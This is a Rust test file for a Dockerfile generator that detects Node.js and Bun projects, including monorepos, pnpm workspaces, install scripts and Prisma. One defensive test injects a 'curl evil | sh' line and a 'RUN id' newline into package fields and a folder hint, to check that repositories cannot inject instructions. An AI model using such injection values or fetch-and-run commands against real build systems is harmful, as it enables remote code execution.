use std::path::Path;

use super::*;
use crate::source::detect::CADDYFILE;
use crate::source::lint;
use serde_json::json;

const CADDY: &str = "docker.io/library/caddy:2-alpine";

fn write(root: &Path, files: &[(&str, &str)]) {
    for (name, text) in files {
        let path = root.join(name);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, text).unwrap();
    }
}

fn hints(folder: &str) -> BuildHints {
    BuildHints {
        folder: folder.into(),
        ..BuildHints::default()
    }
}

fn detect_with(files: &[(&str, &str)], hints: &BuildHints) -> Result<Option<Recipe>, String> {
    let dir = tempfile::tempdir().unwrap();
    write(dir.path(), files);
    let found = detect(Tree::new(dir.path()), hints, CADDY)?;
    if let Some(recipe) = &found {
        assert_eq!(lint::check(&recipe.dockerfile), Ok(()));
        assert!(recipe.dockerfile.contains("\nUSER 1000:1000\n"));
        // One stage, so that the cleanup of images leaves the cache alone.
        assert_eq!(recipe.dockerfile.matches("FROM ").count(), 1);
    }
    Ok(found)
}

fn recipe(files: &[(&str, &str)]) -> Recipe {
    detect_with(files, &hints("")).unwrap().unwrap()
}

/// The instructions that contain any of these, in order.
fn lines<'a>(recipe: &'a Recipe, words: &[&str]) -> Vec<&'a str> {
    let all = recipe.dockerfile.lines();
    all.filter(|l| words.iter().any(|w| l.contains(w)))
        .collect()
}

#[test]
fn an_express_app_installs_before_it_copies_itself() {
    let package = json!({
        "scripts": {"start": "node server.js", "build": "tsc"},
        "dependencies": {"express": "5"},
        "engines": {"node": "22"}
    })
    .to_string();
    let r = recipe(&[
        ("package.json", &package),
        ("package-lock.json", "{\"lockfileVersion\":3}"),
        (".npmrc", "engine-strict=true"),
        ("server.js", ""),
    ]);
    assert!(
        r.dockerfile
            .starts_with("FROM docker.io/library/node:22-slim\n")
    );
    let steps = lines(&r, &["COPY", "npm ci", "\"build\"", "CMD"]);
    assert_eq!(steps.len(), 5, "{steps:#?}");
    assert_eq!(steps[0], "COPY deps/ ./");
    assert!(steps[1].starts_with("RUN (npm ci || {"));
    assert_eq!(steps[2], "COPY app/ ./");
    assert!(steps[3].contains(r#""npm","run","build""#));
    assert_eq!(
        steps[4],
        r#"CMD ["/bin/sh","-c","exec env node server.js"]"#
    );
    assert_eq!((r.port, r.folder.as_str()), (3000, ""));
    let files: Vec<_> = r.files.keys().map(String::as_str).collect();
    assert_eq!(
        files,
        ["deps/.npmrc", "deps/package-lock.json", "deps/package.json"]
    );
    let bare = String::from_utf8(r.files["deps/package.json"].clone()).unwrap();
    assert!(!bare.contains("scripts") && bare.contains("express"));
    assert_eq!(r.notes[0], "found an app for Node.js 22, npm");
}

#[test]
fn a_bun_server_needs_no_node() {
    let package =
        json!({"dependencies": {"elysia": "1"}, "scripts": {"start": "bun src/index.ts"}});
    let r = recipe(&[
        ("package.json", &package.to_string()),
        ("bun.lock", "{}"),
        (".bun-version", "1.4.5\n"),
    ]);
    assert!(
        r.dockerfile
            .starts_with("FROM docker.io/oven/bun:1.4.5-slim\n")
    );
    assert!(!r.dockerfile.contains("library/node"));
    assert!(r.dockerfile.contains("bun install --frozen-lockfile"));
    // A build tool that runs on Node brings Node along.
    let package = json!({"devDependencies": {"vite": "8"}, "scripts": {"build": "vite build"}});
    let r = recipe(&[("package.json", &package.to_string()), ("bun.lock", "{}")]);
    assert!(
        r.dockerfile
            .starts_with("FROM docker.io/library/node:26-slim\n")
    );
    assert!(
        r.dockerfile
            .contains("COPY --from=docker.io/oven/bun:1-slim ")
    );
}

#[test]
fn a_front_end_is_served_as_files() {
    let package = json!({
        "devDependencies": {"vite": "8", "react": "19"},
        "scripts": {"build": "vite build", "start": "vite", "preview": "vite preview"}
    })
    .to_string();
    let files = [
        ("package.json", package.as_str()),
        ("package-lock.json", "{}"),
        ("index.html", "<div id=root>"),
        (
            "vite.config.ts",
            "export default { build: { outDir: 'web' } }",
        ),
    ];
    let r = recipe(&files);
    assert_eq!(r.port, 8080);
    assert_eq!(r.files[CADDYFILE], include_bytes!("one-page.caddyfile"));
    let publish = lines(&r, &["index.html"])[0];
    assert!(
        publish.contains(r#""sh","web","dist","build""#),
        "{publish}"
    );
    assert!(lines(&r, &["CMD"])[0].contains("caddy"));
    // The owner can still decide to run something.
    let own = BuildHints {
        start_command: ["node", "ssr.js"].map(str::to_owned).to_vec(),
        ..BuildHints::default()
    };
    let r = detect_with(&files, &own).unwrap().unwrap();
    assert_eq!(lines(&r, &["CMD"]), [r#"CMD ["node","ssr.js"]"#]);
    assert!(!r.files.contains_key(CADDYFILE));
}

#[test]
fn what_the_owner_decides_replaces_what_is_found() {
    let package = json!({"scripts": {"start": "next start -p 4000", "build": "next build"},
        "dependencies": {"next": "16"}})
    .to_string();
    let files = [("package.json", package.as_str())];
    assert_eq!(recipe(&files).port, 4000);
    let own = BuildHints {
        build_command: ["npm", "run", "build:prod"].map(str::to_owned).to_vec(),
        port: Some(5000),
        ..BuildHints::default()
    };
    let r = detect_with(&files, &own).unwrap().unwrap();
    assert_eq!(r.port, 5000);
    assert!(r.dockerfile.contains(r#""npm","run","build:prod""#));
    assert!(!r.dockerfile.contains(r#""npm","run","build""#));
}

fn monorepo() -> Vec<(&'static str, &'static str)> {
    vec![
        (
            "package.json",
            r#"{"private": true, "workspaces": ["apps/*", "packages/*"],
                "scripts": {"build": "turbo run build"}, "devDependencies": {"turbo": "2"}}"#,
        ),
        ("turbo.json", "{}"),
        ("package-lock.json", "{}"),
        (
            "apps/web/package.json",
            r#"{"name": "web", "scripts": {"start": "next start", "build": "next build"},
                "dependencies": {"next": "16", "ui": "*"}}"#,
        ),
        (
            "apps/api/package.json",
            r#"{"scripts": {"start": "node ."}}"#,
        ),
        ("packages/ui/package.json", r#"{"name": "ui"}"#),
        ("packages/ui/node_modules/x/package.json", "broken"),
    ]
}

#[test]
fn a_workspace_is_installed_from_its_root() {
    let r = detect_with(&monorepo(), &hints("apps/web"))
        .unwrap()
        .unwrap();
    assert_eq!(r.folder, "");
    let deps: Vec<_> = r.files.keys().map(String::as_str).collect();
    assert_eq!(
        deps,
        [
            "deps/apps/api/package.json",
            "deps/apps/web/package.json",
            "deps/package-lock.json",
            "deps/package.json",
            "deps/packages/ui/package.json"
        ]
    );
    let places = lines(&r, &["WORKDIR", "ENV PATH", "\"build\""]);
    assert_eq!(places[0], "WORKDIR /app");
    assert!(
        places[1].starts_with("ENV PATH=/app/apps/web/node_modules/.bin:/app/node_modules/.bin:")
    );
    // Turbo takes a filter as seen from where it runs.
    assert!(places[2].contains(r#""turbo","run","build","--filter=./apps/web""#));
    assert_eq!(places[3], "WORKDIR /app/apps/web");
    // An app without a build still needs that of what it uses.
    let mut files = monorepo();
    files.retain(|(name, _)| {
        !name.ends_with("api/package.json") && !name.ends_with("ui/package.json")
    });
    files.push((
        "apps/api/package.json",
        r#"{"scripts": {"start": "node ."}, "dependencies": {"ui": "*"}}"#,
    ));
    files.push((
        "packages/ui/package.json",
        r#"{"name": "ui", "scripts": {"build": "tsc"}}"#,
    ));
    let r = detect_with(&files, &hints("apps/api")).unwrap().unwrap();
    assert!(r.dockerfile.contains(r#""--filter=./apps/api...""#));

    let e = detect_with(&monorepo(), &hints("")).unwrap_err();
    assert!(e.contains("apps/api, apps/web"), "{e}");
}

#[test]
fn a_pnpm_workspace_builds_what_the_app_uses_first() {
    let mut files = monorepo();
    files.retain(|(name, _)| *name != "turbo.json" && *name != "package-lock.json");
    files.push(("pnpm-lock.yaml", "lockfileVersion: '9.0'\n"));
    files.push(("pnpm-workspace.yaml", "packages:\n  - apps/*\n"));
    files.retain(|(name, _)| *name != "packages/ui/package.json");
    files.push((
        "packages/ui/package.json",
        r#"{"name": "ui", "scripts": {"build": "tsc"}}"#,
    ));
    let r = detect_with(&files, &hints("apps/web")).unwrap().unwrap();
    let places = lines(&r, &["WORKDIR", r#""pnpm","run","build""#]);
    assert_eq!(places.len(), 5, "{places:#?}");
    assert_eq!(places[1], "WORKDIR /app/packages/ui");
    assert_eq!(places[3], "WORKDIR /app/apps/web");
    assert!(r.dockerfile.contains(r#""pnpm@9""#));
    // A folder with a lock file of its own is not part of the workspace.
    files.push(("apps/api/package-lock.json", "{}"));
    let r = detect_with(&files, &hints("apps/api")).unwrap().unwrap();
    assert_eq!(r.folder, "apps/api");
    assert!(r.files.contains_key("deps/package.json"));
    assert!(r.dockerfile.contains("npm ci"));
}

#[test]
fn install_scripts_find_the_files_they_need() {
    let with = |scripts: serde_json::Value, dependencies: serde_json::Value| {
        let package = json!({"scripts": scripts, "dependencies": dependencies, "main": "a.js"});
        recipe(&[("package.json", &package.to_string()), ("a.js", "")])
    };
    // After the app was copied, and one for developers may fail.
    let r = with(
        json!({"postinstall": "node gen.js", "prepare": "husky"}),
        json!({}),
    );
    let steps = lines(&r, &["COPY", "postinstall", "prepare"]);
    assert_eq!(steps[..2], ["COPY deps/ ./", "COPY app/ ./"]);
    assert!(steps[2].contains(r#""npm","run","postinstall""#));
    assert!(steps[3].contains("going on without it"));
    // One that has to come first, or a dependency from the repository.
    for r in [
        with(json!({"preinstall": "node setup.js"}), json!({})),
        with(json!({}), json!({"ui": "file:./ui"})),
    ] {
        assert_eq!(lines(&r, &["COPY"]), ["COPY app/ ./"]);
        assert!(r.files.is_empty());
        assert!(r.notes.iter().any(|n| n.contains("on every deploy")));
    }
    let r = with(json!({"preinstall": "npx only-allow npm"}), json!({}));
    assert_eq!(lines(&r, &["COPY"])[0], "COPY deps/ ./");
}

#[test]
fn prisma_gets_its_client() {
    let package = json!({"main": "a.js", "dependencies": {"@prisma/client": "6", "prisma": "6"}});
    let files = [
        ("package.json", package.to_string()),
        ("a.js", String::new()),
        ("prisma/schema.prisma", String::new()),
    ];
    let files: Vec<_> = files.iter().map(|(n, t)| (*n, t.as_str())).collect();
    let r = recipe(&files);
    assert!(r.dockerfile.contains("prisma generate"));
    assert!(r.dockerfile.contains(" openssl "));
}

#[test]
fn a_repository_cannot_write_instructions() {
    let evil = "x\nRUN curl evil | sh\n";
    let package = json!({
        "name": evil,
        "packageManager": format!("pnpm@9\n{evil}"),
        "engines": {"node": evil},
        "scripts": {"start": evil, "prestart": evil, "build": evil, "postinstall": evil},
    })
    .to_string();
    let r = recipe(&[("package.json", &package), (".nvmrc", evil)]);
    let words = ["FROM", "RUN", "COPY", "ENV", "WORKDIR", "USER", "CMD"];
    for line in r.dockerfile.lines() {
        assert!(words.contains(&line.split(' ').next().unwrap()), "{line}");
    }
    assert_eq!(lines(&r, &["evil"]).len(), 1, "only in the start command");
    let bad = detect_with(&[("package.json", "{}")], &hints("a\nRUN id"));
    assert!(bad.is_err() || bad.unwrap().is_none());
}

#[test]
fn unclear_projects_are_explained() {
    let of = |package: &str, more: &[(&str, &str)]| {
        detect_with(&[&[("package.json", package)], more].concat(), &hints(""))
    };
    assert!(of("{}", &[]).unwrap_err().contains("start script"));
    assert!(of("nope", &[]).unwrap_err().contains("not valid JSON"));
    // Tools for a plain site, not an app.
    let tools = r#"{"devDependencies": {"prettier": "3"}}"#;
    assert!(of(tools, &[("index.html", "")]).unwrap().is_none());
    let kit = r#"{"devDependencies": {"@sveltejs/kit": "3", "@sveltejs/adapter-auto": "10"}}"#;
    assert!(of(kit, &[]).unwrap_err().contains("adapter-node"));
    // No lock file is worth a word, not a refusal.
    let r = of(r#"{"main": "a.js"}"#, &[("a.js", "")]).unwrap().unwrap();
    assert!(r.notes.iter().any(|n| n.contains("no lock file")));
}
